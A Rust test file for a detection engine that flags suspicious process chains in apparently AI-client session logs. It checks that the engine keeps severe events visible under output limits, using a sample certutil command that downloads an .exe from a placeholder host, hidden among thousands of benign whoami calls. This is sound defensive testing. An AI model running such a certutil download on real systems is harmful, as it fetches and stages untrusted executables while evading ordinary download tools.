//! A source with more process chains than its bounds hold decides them from every
//! match, shows the most important of them, and counts the rest.
use super::super::super::DetailedEvaluationOptions;
use super::super::super::event3::{ProjectedSource, project_event3};
use super::*;
use std::collections::BTreeSet;
use telltale_schema::event::{EVIDENCE_OMITTED_FIELD, Event, Event3Record};

/// Downloads a program with a tool that is not made for it.
const DOWNLOAD: &str =
    "cmd.exe /c certutil -urlcache -f https://downloads.example.invalid/i.exe i.exe";

fn is_download(event: &Event) -> bool {
    let mut rules = event.rule_ids.iter();
    rules.any(|rule| rule.contains("certutil"))
}

/// The call at `place`, two hours after the one before it, so that equal ones are
/// no repeats.
fn call(session: &str, place: usize, text: &str) -> CanonicalObservationV2 {
    let hours = 2 * place;
    let time = format!(
        "20{:02}-{:02}-{:02}T{:02}:00:00Z",
        20 + hours / 8_064,
        1 + hours / 672 % 12,
        1 + hours / 24 % 28,
        hours % 24
    );
    command_in(
        session,
        &format!("{session}-{place}"),
        text,
        Some(&time),
        place as u64,
    )
}

fn run(
    observations: &[CanonicalObservationV2],
    detailed: bool,
    work: &EvaluationWorkBudget,
) -> Result<(CanonicalSourceEvaluation, ProjectedSource), ProcessingError> {
    let instance = CorrelationId::source_reported("synthetic-source-instance").unwrap();
    let input = CanonicalSourceInput {
        client: ClientId::Claude,
        source_id: "claude.projects",
        source_instance: Some(&instance),
        observations,
    };
    let rules = telltale_rules::process_chain::load_default_process_chain_rules().unwrap();
    let config = crate::process_chain::ProcessChainConfig {
        max_correlation_risk_per_entity: 1_000,
        ..Default::default()
    };
    let process = Some((&rules, &config));
    let plan = plan(0);
    let evaluation = if detailed {
        let options = DetailedEvaluationOptions::default();
        evaluate_source_with_options_and_work_budget(input, &plan, process, &options, work)?
    } else {
        evaluate_source_with_work_budget(input, &plan, process, work)?
    };
    let projected = project_event3(&evaluation, &context())?;
    Ok((evaluation, projected))
}

fn budget(change: impl FnOnce(&mut SourceBounds)) -> EvaluationWorkBudget {
    let mut bounds = SourceBounds::new(SourceScale::FLOOR);
    change(&mut bounds);
    let mut budget = EvaluationWorkBudget::default().limiting_output();
    budget.set_bounds = Some(bounds);
    budget
}

/// What a process event reports, without the random IDs of events and the clock.
fn report(event: &Event) -> String {
    let mut value = serde_json::to_value(event).unwrap();
    for field in ["event_id", "observed_at", "ingested_at"] {
        value.as_object_mut().unwrap().remove(field);
    }
    for item in value["evidence"].as_array_mut().unwrap() {
        if item["field"] == "correlated_event_ids" {
            *item = serde_json::Value::Null;
        }
    }
    value.to_string()
}

fn process_events(projected: &ProjectedSource) -> Vec<&Event> {
    let events = projected.events.iter();
    events
        .filter(|event| event.event_type == "process_chain")
        .collect()
}

/// Two correlated calls and a program download within many equal calls of one
/// session, and two sessions of one call each.
fn sessions() -> Vec<CanonicalObservationV2> {
    let busy = (0..60).map(|place| match place {
        31 => call("busy", place, "cmd.exe /c hostname"),
        // Within the window of the correlation.
        32 => command_in(
            "busy",
            "busy-32",
            "cmd.exe /c whoami",
            Some("2020-01-03T14:05:00Z"),
            32,
        ),
        40 => call("busy", place, DOWNLOAD),
        _ => call("busy", place, "whoami"),
    });
    [call("a-short", 0, "whoami")]
        .into_iter()
        .chain(busy)
        .chain([call("z-short", 0, "whoami")])
        .collect()
}

#[test]
fn chains_shown_are_a_selection_of_all_of_them() {
    let observations = sessions();
    for detailed in [false, true] {
        let (whole, all) = run(&observations, detailed, &budget(|_| ())).unwrap();
        assert!(all.omissions.is_empty());
        let reports = process_events(&all).into_iter().map(report);
        let reports = reports.collect::<Vec<_>>();
        assert!(reports.len() > 60, "{}", reports.len());
        let correlation = |event: &&Event| event.tags.iter().any(|tag| tag == "correlation");
        assert_eq!(
            process_events(&all).into_iter().filter(correlation).count(),
            1
        );
        let mut last = 0;
        for kept in [1, 3, 5, 6, 8, 12, 20, 40, 60, 80] {
            let limits = || {
                budget(|bounds| {
                    bounds.compatibility_bytes = 20_000;
                    bounds.kept_chains = kept;
                })
            };
            let (evaluation, limited) = run(&observations, detailed, &limits()).unwrap();
            let shown = process_events(&limited);
            // Each says what it says when all are shown, in the same order.
            let mut rest = reports.iter();
            for event in &shown {
                let report = report(event);
                assert!(rest.any(|other| *other == report), "{detailed} {kept}");
                Event3Record::from_json(&serde_json::to_vec(event).unwrap()).unwrap();
            }
            assert_eq!(
                limited.omissions.process_events,
                reports.len() - shown.len(),
                "{detailed} {kept}"
            );
            assert!(shown.len() >= last && shown.len() <= kept.max(5), "{kept}");
            last = shown.len();
            let limit = VisibilityLimit::ProcessEventsOmitted;
            assert_eq!(
                evaluation.visibility_limits().contains(&limit),
                shown.len() < reports.len()
            );
            // Each session shows its most important, and soon a correlation, which
            // is never without its steps.
            let sessions = shown.iter().map(|event| event.session_id.as_str());
            assert_eq!(
                sessions.collect::<BTreeSet<_>>(),
                ["a-short", "busy", "z-short"].into()
            );
            let severe = shown.iter().filter(|event| is_download(event));
            assert_eq!(severe.count(), 1, "{kept}");
            let correlations = shown.iter().copied().filter(correlation).count();
            assert_eq!(correlations, usize::from(kept >= 6), "{kept}");
            // Rules and scores do not depend on it, nor which actions have events.
            assert_eq!(evaluation.sessions().len(), whole.sessions().len());
            if detailed {
                let actions = limited.action_findings.len();
                assert_eq!(actions, shown.len());
                assert_eq!(
                    actions + limited.omissions.action_records,
                    all.action_findings.len()
                );
                assert!(
                    limited
                        .action_findings
                        .iter()
                        .all(|action| action.session_event_index().is_some())
                );
            }
        }
        assert_eq!(last, reports.len());
    }
}

/// Repeats past the hour are results of their own, and one of the calls among
/// them downloads a program.
#[test]
fn four_thousand_calls_do_not_hide_a_program_download() {
    let hidden = 2_711;
    let observations = (0..4_000)
        .map(|place| {
            call(
                "busy",
                place,
                if place == hidden { DOWNLOAD } else { "whoami" },
            )
        })
        .collect::<Vec<_>>();
    for detailed in [false, true] {
        let failing = run(&observations, detailed, &EvaluationWorkBudget::default());
        assert_eq!(failing.err(), Some(ProcessingError::Bounds));
        let limiting = EvaluationWorkBudget::default().limiting_output();
        let (_, projected) = run(&observations, detailed, &limiting).unwrap();
        let shown = process_events(&projected);
        let severe = shown
            .iter()
            .filter(|event| event.rule_ids != ["procchain.discovery.cmd_whoami"])
            .collect::<Vec<_>>();
        assert!(!severe.is_empty());
        for event in severe {
            assert!(
                serde_json::to_string(event)
                    .unwrap()
                    .contains("downloads.example.invalid")
            );
        }
        assert!(shown.len() > 100 && shown.len() <= 256, "{}", shown.len());
        assert_eq!(shown.len() + projected.omissions.process_events, 4_000);
    }
}

/// One call can match as often as its text has room for.
#[test]
fn a_call_with_hundreds_of_matches_counts_the_ones_it_does_not_show() {
    let text = "whoami; ".repeat(500);
    let observations = [call("first", 0, DOWNLOAD), call("second", 0, &text)];
    let limiting = budget(|bounds| bounds.projection_items = 500);
    let (evaluation, projected) = run(&observations, true, &limiting).unwrap();
    assert!(evaluation.unevaluated().is_empty());
    let shown = process_events(&projected);
    let event = shown
        .iter()
        .find(|event| event.session_id == "second")
        .unwrap();
    let count = |field| {
        event
            .evidence
            .iter()
            .filter(move |item| item.field == field)
    };
    let variants = count("process_context_variant").count();
    assert!((1..=64).contains(&variants), "{variants}");
    let omitted = count(EVIDENCE_OMITTED_FIELD)
        .map(|item| item.redacted_value.parse::<usize>().unwrap())
        .sum::<usize>();
    assert_eq!(1 + variants + omitted, 500);
    assert_eq!(projected.omissions.process_events, 0);
    assert!(shown.iter().any(|event| event.session_id == "first"));
}

/// Matches held to decide the sessions have a bound of their own, and a call
/// past it is named.
#[test]
fn calls_past_the_matches_a_source_holds_are_named() {
    let observations = (0..40)
        .map(|place| call("busy", place, "whoami"))
        .collect::<Vec<_>>();
    let limits = budget(|bounds| bounds.chain_matches = 30);
    let (evaluation, projected) = run(&observations, false, &limits).unwrap();
    assert_eq!(process_events(&projected).len(), 30);
    assert_eq!(evaluation.unevaluated().len(), 10);
    assert!(
        evaluation
            .visibility_limits()
            .contains(&VisibilityLimit::DetectorNotEvaluated)
    );
}
